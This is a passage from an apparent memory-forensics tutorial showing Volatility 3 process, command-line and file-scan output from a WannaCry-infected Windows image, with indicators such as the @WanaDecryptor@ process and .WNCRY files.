<span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span> 260	664	svchost<span class="token punctuation">.</span>exe	0x81fb95d8	5	105	0	False	2017-05-12 21:22:18<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span> 904	664	svchost<span class="token punctuation">.</span>exe	0x821b5230	9	227	0	False	2017-05-12 21:22:03<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span> 1484	664	spoolsv<span class="token punctuation">.</span>exe	0x821e2da0	14	124	0	False	2017-05-12 21:22:09<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span> 1084	664	svchost<span class="token punctuation">.</span>exe	0x8203b7a8	6	72	0	False	2017-05-12 21:22:03<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span><span class="token operator">*</span><span class="token operator">*</span> 676	620	lsass<span class="token punctuation">.</span>exe	0x82191658	23	353	0	False	2017-05-12 21:22:01<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span><span class="token operator">*</span> 596	348	csrss<span class="token punctuation">.</span>exe	0x82161da0	12	352	0	False	2017-05-12 21:22:00<span class="token punctuation">.</span>000000 	N/A
1636	1608	explorer<span class="token punctuation">.</span>exe	0x821d9da0	11	331	0	False	2017-05-12 21:22:10<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span> 1956	1636	ctfmon<span class="token punctuation">.</span>exe	0x82231da0	1	86	0	False	2017-05-12 21:22:14<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span> 1940	1636	tasksche<span class="token punctuation">.</span>exe	0x82218da0	7	51	0	False	2017-05-12 21:22:14<span class="token punctuation">.</span>000000 	N/A
<span class="token operator">*</span><span class="token operator">*</span> 740	1940	@WanaDecryptor@	0x81fde308	2	70	0	False	2017-05-12 21:22:22<span class="token punctuation">.</span>000000 	N/A</code></pre></div></div></details><br/><h3><span>PsList</span></h3><p>This plugin is used to list all currently active processes in the machine.</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">root@MACHINE_IP:<span class="token operator">/</span>home/ubuntu/Desktop/tasks/Wcry_memory_image$ vol3 <span class="token operator">-</span>f wcry<span class="token punctuation">.</span>mem windows<span class="token punctuation">.</span>pslist<span class="token punctuation">.</span>PsList
Volatility 3 Framework 2<span class="token punctuation">.</span>0<span class="token punctuation">.</span>0
Progress:  100<span class="token punctuation">.</span>00		PDB scanning finished</code></pre></div></div><details><summary><b>View Results</b></summary><div><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">PID	PPID	ImageFileName	Offset<span class="token punctuation">(</span>V<span class="token punctuation">)</span>	Threads	Handles	SessionId	Wow64	CreateTime	ExitTime	File output

4	0	System	0x823c8830	51	244	N/A	False	N/A	N/A	Disabled
348	4	smss<span class="token punctuation">.</span>exe	0x82169020	3	19	N/A	False	2017-05-12 21:21:55<span class="token punctuation">.</span>000000 	N/A	Disabled
596	348	csrss<span class="token punctuation">.</span>exe	0x82161da0	12	352	0	False	2017-05-12 21:22:00<span class="token punctuation">.</span>000000 	N/A	Disabled
620	348	winlogon<span class="token punctuation">.</span>exe	0x8216e020	23	536	0	False	2017-05-12 21:22:01<span class="token punctuation">.</span>000000 	N/A	Disabled
664	620	services<span class="token punctuation">.</span>exe	0x821937f0	15	265	0	False	2017-05-12 21:22:01<span class="token punctuation">.</span>000000 	N/A	Disabled
676	620	lsass<span class="token punctuation">.</span>exe	0x82191658	23	353	0	False	2017-05-12 21:22:01<span class="token punctuation">.</span>000000 	N/A	Disabled
836	664	svchost<span class="token punctuation">.</span>exe	0x8221a2c0	19	211	0	False	2017-05-12 21:22:02<span class="token punctuation">.</span>000000 	N/A	Disabled
904	664	svchost<span class="token punctuation">.</span>exe	0x821b5230	9	227	0	False	2017-05-12 21:22:03<span class="token punctuation">.</span>000000 	N/A	Disabled
1024	664	svchost<span class="token punctuation">.</span>exe	0x821af7e8	79	1366	0	False	2017-05-12 21:22:03<span class="token punctuation">.</span>000000 	N/A	Disabled
1084	664	svchost<span class="token punctuation">.</span>exe	0x8203b7a8	6	72	0	False	2017-05-12 21:22:03<span class="token punctuation">.</span>000000 	N/A	Disabled
1152	664	svchost<span class="token punctuation">.</span>exe	0x821bea78	10	173	0	False	2017-05-12 21:22:06<span class="token punctuation">.</span>000000 	N/A	Disabled
1484	664	spoolsv<span class="token punctuation">.</span>exe	0x821e2da0	14	124	0	False	2017-05-12 21:22:09<span class="token punctuation">.</span>000000 	N/A	Disabled
1636	1608	explorer<span class="token punctuation">.</span>exe	0x821d9da0	11	331	0	False	2017-05-12 21:22:10<span class="token punctuation">.</span>000000 	N/A	Disabled
1940	1636	tasksche<span class="token punctuation">.</span>exe	0x82218da0	7	51	0	False	2017-05-12 21:22:14<span class="token punctuation">.</span>000000 	N/A	Disabled
1956	1636	ctfmon<span class="token punctuation">.</span>exe	0x82231da0	1	86	0	False	2017-05-12 21:22:14<span class="token punctuation">.</span>000000 	N/A	Disabled
260	664	svchost<span class="token punctuation">.</span>exe	0x81fb95d8	5	105	0	False	2017-05-12 21:22:18<span class="token punctuation">.</span>000000 	N/A	Disabled
740	1940	@WanaDecryptor@	0x81fde308	2	70	0	False	2017-05-12 21:22:22<span class="token punctuation">.</span>000000 	N/A	Disabled
1768	1024	wuauclt<span class="token punctuation">.</span>exe	0x81f747c0	7	132	0	False	2017-05-12 21:22:52<span class="token punctuation">.</span>000000 	N/A	Disabled
544	664	alg<span class="token punctuation">.</span>exe	0x82010020	6	101	0	False	2017-05-12 21:22:55<span class="token punctuation">.</span>000000 	N/A	Disabled
1168	1024	wscntfy<span class="token punctuation">.</span>exe	0x81fea8a0	1	37	0	False	2017-05-12 21:22:56<span class="token punctuation">.</span>000000 	N/A	Disabled</code></pre></div></div><br/></div></details><br/><h3><span>CmdLine</span></h3><p>This plugin is used to list process command line arguments.</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">root@MACHINE_IP:<span class="token operator">/</span>home/ubuntu/Desktop/tasks/Wcry_memory_image$ vol3 <span class="token operator">-</span>f wcry<span class="token punctuation">.</span>mem windows<span class="token punctuation">.</span>cmdline<span class="token punctuation">.</span>CmdLine
Volatility 3 Framework 2<span class="token punctuation">.</span>0<span class="token punctuation">.</span>0
Progress:  100<span class="token punctuation">.</span>00		PDB scanning finished</code></pre></div></div><details><summary><b>View Results</b></summary><div><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">PID	<span class="token keyword">Process</span>	Args

4	System	Required memory at 0x10 is not valid <span class="token punctuation">(</span><span class="token keyword">process</span> exited?<span class="token punctuation">)</span>
348	smss<span class="token punctuation">.</span>exe	\SystemRoot\System32\smss<span class="token punctuation">.</span>exe
596	csrss<span class="token punctuation">.</span>exe	C:\WINDOWS\system32\csrss<span class="token punctuation">.</span>exe ObjectDirectory=\Windows SharedSection=1024<span class="token punctuation">,</span>3072<span class="token punctuation">,</span>512 Windows=On SubSystemType=Windows ServerDll=basesrv<span class="token punctuation">,</span>1 ServerDll=winsrv:UserServerDllInitialization<span class="token punctuation">,</span>3 ServerDll=winsrv:ConServerDllInitialization<span class="token punctuation">,</span>2 ProfileControl=Off MaxRequestThreads=16
620	winlogon<span class="token punctuation">.</span>exe	winlogon<span class="token punctuation">.</span>exe
664	services<span class="token punctuation">.</span>exe	C:\WINDOWS\system32\services<span class="token punctuation">.</span>exe
676	lsass<span class="token punctuation">.</span>exe	C:\WINDOWS\system32\lsass<span class="token punctuation">.</span>exe
836	svchost<span class="token punctuation">.</span>exe	C:\WINDOWS\system32\svchost <span class="token operator">-</span>k DcomLaunch
904	svchost<span class="token punctuation">.</span>exe	C:\WINDOWS\system32\svchost <span class="token operator">-</span>k rpcss
1024	svchost<span class="token punctuation">.</span>exe	C:\WINDOWS\System32\svchost<span class="token punctuation">.</span>exe <span class="token operator">-</span>k netsvcs
1084	svchost<span class="token punctuation">.</span>exe	C:\WINDOWS\system32\svchost<span class="token punctuation">.</span>exe <span class="token operator">-</span>k NetworkService
1152	svchost<span class="token punctuation">.</span>exe	C:\WINDOWS\system32\svchost<span class="token punctuation">.</span>exe <span class="token operator">-</span>k LocalService
1484	spoolsv<span class="token punctuation">.</span>exe	C:\WINDOWS\system32\spoolsv<span class="token punctuation">.</span>exe
1636	explorer<span class="token punctuation">.</span>exe	C:\WINDOWS\Explorer<span class="token punctuation">.</span>EXE
1940	tasksche<span class="token punctuation">.</span>exe	<span class="token string">"C:\Intel\ivecuqmanpnirkt615\tasksche.exe"</span> 
1956	ctfmon<span class="token punctuation">.</span>exe	<span class="token string">"C:\WINDOWS\system32\ctfmon.exe"</span> 
260	svchost<span class="token punctuation">.</span>exe	C:\WINDOWS\system32\svchost<span class="token punctuation">.</span>exe <span class="token operator">-</span>k LocalService
740	@WanaDecryptor@	@WanaDecryptor@<span class="token punctuation">.</span>exe
1768	wuauclt<span class="token punctuation">.</span>exe	<span class="token string">"C:\WINDOWS\system32\wuauclt.exe"</span><span class="token operator">/</span>RunStoreAsComServer Local\<span class="token punctuation">[</span>400<span class="token punctuation">]</span>SUSDS81a6658cb72fa845814e75cca9a42bf2
544	alg<span class="token punctuation">.</span>exe	C:\WINDOWS\System32\alg<span class="token punctuation">.</span>exe
1168	wscntfy<span class="token punctuation">.</span>exe	C:\WINDOWS\system32\wscntfy<span class="token punctuation">.</span>exe</code></pre></div></div><br/></div></details><br/><h3><span>FileScan</span></h3><p>This plugin scans for file objects in a particular Windows memory image. The results have more than 1,400 lines.</p><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">root@MACHINE_IP:<span class="token operator">/</span>home/ubuntu/Desktop/tasks/Wcry_memory_image$ vol3 <span class="token operator">-</span>f wcry<span class="token punctuation">.</span>mem windows<span class="token punctuation">.</span>filescan<span class="token punctuation">.</span>FileScan
Volatility 3 Framework 2<span class="token punctuation">.</span>0<span class="token punctuation">.</span>0
Progress:  100<span class="token punctuation">.</span>00		PDB scanning finished</code></pre></div></div><details><summary><b>View Results</b></summary><div class="terminal-container"><div class="terminal-content"><div class="terminal-top">Terminal</div><pre class="terminal-code language-powershell"><code class="language-powershell">Offset	Name	Size
0x1f40310	\Endpoint	112
0x1f65718	\Endpoint	112
0x1f66cd8	\WINDOWS\system32\wbem\wmipcima<span class="token punctuation">.</span>dll	112
0x1f67198	\WINDOWS\Prefetch\TASKDL<span class="token punctuation">.</span>EXE-01687054<span class="token punctuation">.</span>pf	112
0x1f67a70	\WINDOWS\system32\security<span class="token punctuation">.</span>dll	112
0x1f67c68	\boot<span class="token punctuation">.</span>ini	112
0x1f67ef8	\WINDOWS\system32\cfgmgr32<span class="token punctuation">.</span>dll	112
0x1f684d0	\WINDOWS\system32\wbem\framedyn<span class="token punctuation">.</span>dll	112
0x1f686d8	\WINDOWS\system32\wbem\cimwin32<span class="token punctuation">.</span>dll	112
0x1f6a7f0	\WINDOWS\system32\kmddsp<span class="token punctuation">.</span>tsp	112
0x1f6ae20	\<span class="token variable">$Directory</span>	112
0x1f6b9b0	\<span class="token variable">$Directory</span>	112
0x1f6bbf8	\<span class="token variable">$Directory</span>	112
0x1f6bdc8	\PIPE_EVENTROOT\CIMV2SCM EVENT PROVIDER	112
0x1f6be60	\WINDOWS\win<span class="token punctuation">.</span>ini	112
0x1f6bf90	\<span class="token variable">$Directory</span>	112
0x1f6c2a8	\<span class="token variable">$Directory</span>	112
0x1f6c3b8	\<span class="token variable">$Directory</span>	112
0x1f6cea0	\<span class="token variable">$Directory</span>	112
0x1f6d158	\lsass	112
0x1f6d4a8	\<span class="token variable">$Directory</span>	112
0x1f6dba8	\<span class="token variable">$Directory</span>	112
0x1f6e188	\<span class="token variable">$Directory</span>	112
0x1f6e6a0	\<span class="token variable">$Directory</span>	112
0x1f70708	\WINDOWS\system32\rastapi<span class="token punctuation">.</span>dll	112
0x1f71190	\<span class="token variable">$Directory</span>	112
0x1f71b88	\WINDOWS\system32\wbem\Logs\wbemess<span class="token punctuation">.</span>log	112
0x1f72f90	\<span class="token variable">$Directory</span>	112
0x1f732b0	\WINDOWS\system32\uniplat<span class="token punctuation">.</span>dll	112
0x1f735d8	\<span class="token variable">$Directory</span>	112
0x1f753d8	\WINDOWS\system32	112
0x1f75888	\<span class="token variable">$Directory</span>	112
0x1f75ba8	\<span class="token variable">$Directory</span>	112
0x1f75df0	\<span class="token variable">$Directory</span>	112
0x1f761a8	\<span class="token variable">$Directory</span>	112
0x1f76368	\<span class="token variable">$Directory</span>	112
0x1f769e0	\<span class="token variable">$Directory</span>	112
0x1f76b10	\<span class="token variable">$Directory</span>	112
0x1f76e58	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\desktop<span class="token punctuation">.</span>ini	112
0x1f76f48	\<span class="token variable">$Directory</span>	112
0x1f77028	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\Accessibility\desktop<span class="token punctuation">.</span>ini	112
0x1f77298	\<span class="token variable">$Directory</span>	112
0x1f77728	\<span class="token variable">$Directory</span>	112
0x1f7a190	\<span class="token variable">$Directory</span>	112
0x1f7a590	\<span class="token variable">$Directory</span>	112
0x1f7a990	\<span class="token variable">$Directory</span>	112
0x1f7aea0	\<span class="token variable">$Directory</span>	112
0x1f7b308	\<span class="token variable">$Directory</span>	112
0x1f7b748	\<span class="token variable">$Directory</span>	112
0x1f7bbd0	\<span class="token variable">$Directory</span>	112
0x1f7d518	\<span class="token variable">$Directory</span>	112
0x1f7da18	\Documents and Settings\All Users\Application <span class="token keyword">Data</span>\Microsoft\User Account Pictures\Default Pictures\butterfly<span class="token punctuation">.</span>bmp<span class="token punctuation">.</span>WNCRY	112
0x1f7dae0	\<span class="token variable">$Directory</span>	112
0x1f7f180	\Documents and Settings\donny\My Documents\My Pictures\Desktop<span class="token punctuation">.</span>ini	112
0x1f7f218	\WINDOWS\system32\rasqec<span class="token punctuation">.</span>dll	112
0x1f7f538	\WINDOWS\WindowsUpdate<span class="token punctuation">.</span>log	112
0x1f80bd8	\<span class="token variable">$Directory</span>	112
0x1f81548	\WINDOWS\system32\wbem\framedyn<span class="token punctuation">.</span>dll	112
0x1f83390	\<span class="token variable">$Directory</span>	112
0x1f83758	\WINDOWS\Fonts\times<span class="token punctuation">.</span>ttf	112
0x1f840a0	\<span class="token variable">$Directory</span>	112
0x1f866b8	\<span class="token variable">$Directory</span>	112
0x1f87028	\WINDOWS\system32\c_1258<span class="token punctuation">.</span>nls	112
0x1f871a0	\Intel\ivecuqmanpnirkt615\@WanaDecryptor@<span class="token punctuation">.</span>exe	112
0x1f87c10	\WINDOWS\Fonts\timesbd<span class="token punctuation">.</span>ttf	112
0x1f87f08	\WINDOWS\system32\msls31<span class="token punctuation">.</span>dll	112
0x1f88140	\WINDOWS\system32\c_1257<span class="token punctuation">.</span>nls	112
0x1f885e8	\WINDOWS\system32\c_1256<span class="token punctuation">.</span>nls	112
0x1f88d00	\WINDOWS\system32\c_1254<span class="token punctuation">.</span>nls	112
0x1f8d548	\<span class="token variable">$Directory</span>	112
0x1f8f798	\<span class="token variable">$Directory</span>	112
0x1f8f9c0	\<span class="token variable">$Directory</span>	112
0x1f8fbf8	\<span class="token variable">$Directory</span>	112
0x1f90438	\<span class="token variable">$Directory</span>	112
0x1f90a38	\<span class="token variable">$Directory</span>	112
0x1f90ea0	\<span class="token variable">$Directory</span>	112
0x1f92cf0	\<span class="token variable">$Directory</span>	112
0x1f92d88	\ROUTER	112
0x1f95c28	\<span class="token variable">$Directory</span>	112
0x1f990d8	\srvsvc	112
0x1f997c8	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x1f99a18	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x1f99ab0	\trkwks	112
0x1f99d20	\<span class="token variable">$Directory</span>	112
0x1f9a848	\WINDOWS\system32\c_1255<span class="token punctuation">.</span>nls	112
0x1f9aea8	\WINDOWS\system32\c_1253<span class="token punctuation">.</span>nls	112
0x1f9fe18	\lsass	112
0x1fa1e60	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x1fa1ef8	\winreg	112
0x1fa1f90	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x1fa2c88	\WINDOWS\WindowsUpdate<span class="token punctuation">.</span>log	112
0x1fa30c0	\<span class="token variable">$Directory</span>	112
0x1fa55b0	\<span class="token variable">$Directory</span>	112
0x1fa6960	\<span class="token variable">$Directory</span>	112
0x1fa6ba8	\<span class="token variable">$Directory</span>	112
0x1fa6df0	\<span class="token variable">$Directory</span>	112
0x1fa8cc0	\WINDOWS\WinSxS\Manifests\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202<span class="token punctuation">.</span>Manifest	112
0x1fac638	\<span class="token variable">$Directory</span>	112
0x1facf28	\<span class="token variable">$Directory</span>	112
0x1fb12c0	\<span class="token punctuation">{</span>9B365890-165F-11D0-A195-0020AFD156E4<span class="token punctuation">}</span>	112
0x1fb17a8	\Intel\ivecuqmanpnirkt615\@WanaDecryptor@<span class="token punctuation">.</span>exe	112
0x1fb1880	\WINDOWS\Debug\UserMode\userenv<span class="token punctuation">.</span>log	112
0x1fb1a40	\WINDOWS\pchealth\helpctr\BATCH	112
0x1fb2278	\Intel\ivecuqmanpnirkt615\taskse<span class="token punctuation">.</span>exe	112
0x1fb3d10	\keysvc	112
0x1fb5620	\WINDOWS\system32\wbem\wmipcima<span class="token punctuation">.</span>dll	112
0x1fb6310	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Startup\desktop<span class="token punctuation">.</span>ini	112
0x1fb7650	\WINDOWS\system32\mfc42<span class="token punctuation">.</span>dll	112
0x1fb78a0	\<span class="token variable">$Directory</span>	112
0x1fb7eb8	\keysvc	112
0x1fb7f50	\DAV RPC SERVICE	112
0x1fb8350	\srvsvc	112
0x1fb88c8	\lsass	112
0x1fba540	\WINDOWS\system32\wbem\Logs\wbemcore<span class="token punctuation">.</span>log	112
0x1fbad10	\47	112
0x1fbc250	\<span class="token variable">$Directory</span>	112
0x1fbce00	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x1fbcef8	\Intel\ivecuqmanpnirkt615\u<span class="token punctuation">.</span>wnry	112
0x1fde628	\WINDOWS\system32\ntlanman<span class="token punctuation">.</span>dll	112
0x1fde6c0	\WINDOWS\system32\netui0<span class="token punctuation">.</span>dll	112
0x1fe4f90	\<span class="token variable">$Directory</span>	112
0x1fe5858	\Endpoint	112
0x1fe5a40	\<span class="token variable">$Directory</span>	112
0x1fe5b50	\<span class="token variable">$Directory</span>	112
0x1fe65c8	\PIPE_EVENTROOT\CIMV2SCM EVENT PROVIDER	112
0x1fe6718	\<span class="token variable">$Directory</span>	112
0x1fe6b40	\<span class="token variable">$Directory</span>	112
0x1fe6d20	\<span class="token variable">$Directory</span>	112
0x1fe7c48	\<span class="token punctuation">{</span>9B365890-165F-11D0-A195-0020AFD156E4<span class="token punctuation">}</span>	112
0x1fe7d00	\winreg	112
0x1fe7f90	\<span class="token punctuation">{</span>9B365890-165F-11D0-A195-0020AFD156E4<span class="token punctuation">}</span>	112
0x1fe8390	\PCHFaultRepExecPipe	112
0x1fe8940	\<span class="token variable">$Directory</span>	112
0x1fec388	\WINDOWS\system32\c_1251<span class="token punctuation">.</span>nls	112
0x1fec580	\WINDOWS\system32\c_949<span class="token punctuation">.</span>nls	112
0x1fec6b8	\<span class="token variable">$Directory</span>	112
0x1fee638	\WINDOWS\system32\wbem\cimwin32<span class="token punctuation">.</span>dll	112
0x1ff7c78	\WINDOWS\system32\h323<span class="token punctuation">.</span>tsp	112
0x1ff7d10	\WINDOWS\system32\ipconf<span class="token punctuation">.</span>tsp	112
0x1ff8bd8	\WINDOWS\system32\security<span class="token punctuation">.</span>dll	112
0x2004650	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x20046e8	\net\NtControlPipe7	112
0x2005848	\SfcApi	112
0x2005930	\SfcApi	112
0x200cd20	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x200d6b0	\WINDOWS\SchedLgU<span class="token punctuation">.</span>Txt	112
0x200df90	\Endpoint	112
0x20147a8	\WINDOWS\0<span class="token punctuation">.</span>log	112
0x2014a38	\PCHHangRepExecPipe	112
0x2014b30	\srvsvc	112
0x201f820	\WINDOWS\system32\mui\041D	112
0x201f948	\WINDOWS\system32\mui\041b	112
0x2021820	\WINDOWS\system32\mui\0419	112
0x2021948	\WINDOWS\system32\mui\0416	112
0x2022678	\<span class="token variable">$Directory</span>	112
0x2022720	\<span class="token variable">$Directory</span>	112
0x2022998	\WINDOWS\system32\narrator<span class="token punctuation">.</span>exe	112
0x2025870	\WINDOWS\system32\mui\0415	112
0x2025998	\WINDOWS\system32\mui\0414	112
0x2026818	\WINDOWS\system32\mui\0413	112
0x2026900	\WINDOWS\system32\mui\0412	112
0x2026998	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x20288d8	\WINDOWS\Help\Tours\mmTour	112
0x2028998	\WINDOWS\system32\IME\TINTLGNT	112
0x2029848	\WINDOWS\system32\spool\drivers\color	112
0x2029970	\WINDOWS\PeerNet	112
0x202a6b0	\Program Files\Common Files\Microsoft Shared\Speech\1033	112
0x202a748	\Program Files\Common Files\SpeechEngines\Microsoft	112
0x202a870	\WINDOWS\system32\wbem\snmp	112
0x202a998	\WINDOWS\Resources\Themes\Luna\Shell\Metallic	112
0x202b638	\Program Files\Internet Explorer	112
0x202b8b0	\Program Files\Common Files\Microsoft Shared\VGX	112
0x202c938	\Documents and Settings\LocalService\NTUSER<span class="token punctuation">.</span>DAT	112
0x202d848	\Program Files\Common Files\MSSoap\Binaries\Resources\1033	112
0x202d998	\Program Files\Common Files\MSSoap\Binaries	112
0x202e820	\WINDOWS\system32\oobe	112
0x202e948	\Program Files\Outlook Express	112
0x2030998	\spoolss	112
0x2031710	\WINDOWS\ime\chsime\applets	112
0x2031970	\Program Files\Windows NT\Pinball	112
0x2033748	\WINDOWS\ime\shared\res	112
0x2033870	\WINDOWS\system32\npp	112
0x2033998	\WINDOWS\mui	112
0x20348e8	\net\NtControlPipe5	112
0x2037718	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x203c918	\WINDOWS\system32	112
0x203f7b8	\Program Files\Common Files\SpeechEngines\Microsoft\TTS\1033	112
0x203f8e0	\WINDOWS\system32\Restore	112
0x2042718	\Documents and Settings\LocalService\Local Settings\Application <span class="token keyword">Data</span>\Microsoft\Windows\UsrClass<span class="token punctuation">.</span>dat	112
0x20456b8	\WINDOWS\Resources\Themes\Luna\Shell\Homestead	112
0x2045870	\WINDOWS\Resources\Themes\Luna\Shell\NormalColor	112
0x2045998	\Program Files\Common Files\Microsoft Shared\Speech	112
0x2084c78	\WINDOWS\system32\hidphone<span class="token punctuation">.</span>tsp	112
0x2084d10	\WINDOWS\system32\h323log<span class="token punctuation">.</span>txt	112
0x20865f0	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x2088ab8	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x2088bf0	\Documents and Settings\All Users\<span class="token function">Start</span> Menu\Programs\Accessories\Communications\Wireless Network Setup Wizard<span class="token punctuation">.</span>lnk	112
0x2089978	\<span class="token variable">$Directory</span>	112
0x2089bd0	\WINDOWS\system32\magnify<span class="token punctuation">.</span>exe	112
0x208b198	\<span class="token variable">$Directory</span>	112
0x208b5d8	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x208c5f8	\WINDOWS\system32\mui\0424	112
0x208c720	\WINDOWS\system32\mui\041f	112
0x208d238	\EVENTLOG	112
0x209db50	\WINDOWS\WinSxS\Policies\x86_policy<span class="token punctuation">.</span>6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_x-ww_5ddad775\6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028<span class="token punctuation">.</span>Policy	112
0x209dbe8	\Intel\ivecuqmanpnirkt615\00000000<span class="token punctuation">.</span>res	112
0x209ddb0	\WINDOWS\system32\wbem\wmiprvse<span class="token punctuation">.</span>exe	112
0x209de48	\Intel\ivecuqmanpnirkt615\b<span class="token punctuation">.</span>wnry	112
0x209e1c0	\<span class="token variable">$Directory</span>	112
0x209e3a0	\<span class="token variable">$Directory</span>	112
0x209e580	\<span class="token variable">$Directory</span>	112
0x20a0e38	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x215b838	\browser	112
0x215c230	\WINDOWS\ime\imjp8_1\applets	112
0x215c418	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>Common-Controls_6595b64144ccf1df_6<span class="token punctuation">.</span>0<span class="token punctuation">.</span>2600<span class="token punctuation">.</span>6028_x-ww_61e65202	112
0x215cad0	\Documents and Settings\donny\<span class="token function">Start</span> Menu\Programs\Accessories\desktop<span class="token punctuation">.</span>ini	112
0x215e330	\<span class="token variable">$Directory</span>	112
0x215e648	\<span class="token variable">$Directory</span>	112
0x2162028	\net\NtControlPipe1	112
0x2162d50	\<span class="token variable">$Directory</span>	112
0x2162df8	\<span class="token variable">$Directory</span>	112
0x2162f90	\WINDOWS\system32\wucltui<span class="token punctuation">.</span>dll	112
0x2164698	\<span class="token variable">$Directory</span>	112
0x2164740	\<span class="token variable">$Directory</span>	112
0x2164ed0	\<span class="token variable">$Directory</span>	112
0x2165a80	\<span class="token variable">$Directory</span>	112
0x2167f90	\<span class="token variable">$Directory</span>	112
0x216a028	\atsvc	112
0x216a0d0	\epmapper	112
0x216b038	\<span class="token variable">$Directory</span>	112
0x216b310	\WINDOWS\system32\config\system	112
0x216b3a8	\WINDOWS\system32\config\SECURITY	112
0x216be98	\<span class="token variable">$Directory</span>	112
0x216c270	\WINDOWS\system32\olesvr32<span class="token punctuation">.</span>dll	112
0x216cc68	\WINDOWS\WinSxS\x86_Microsoft<span class="token punctuation">.</span>Windows<span class="token punctuation">.</span>GdiPlus_6595b64144ccf1df_1<span class="token punctuation">.</span>0<span class="token punctuation">.</span>6002<span class="token punctuation">.</span>23084_x-ww_f3f35550\GdiPlus<span class="token punctuation">.</span>dll	112
0x216cef8	\WINDOWS\system32\url<span class="token punctuation">.</span>dll	112
0x216cf90	\WINDOWS\system32\olethk32<span class="token punctuation">.</span>dll	112
0x2170b38	\Endpoint	112
0x2172038	\<span class="token variable">$Directory</span>	112
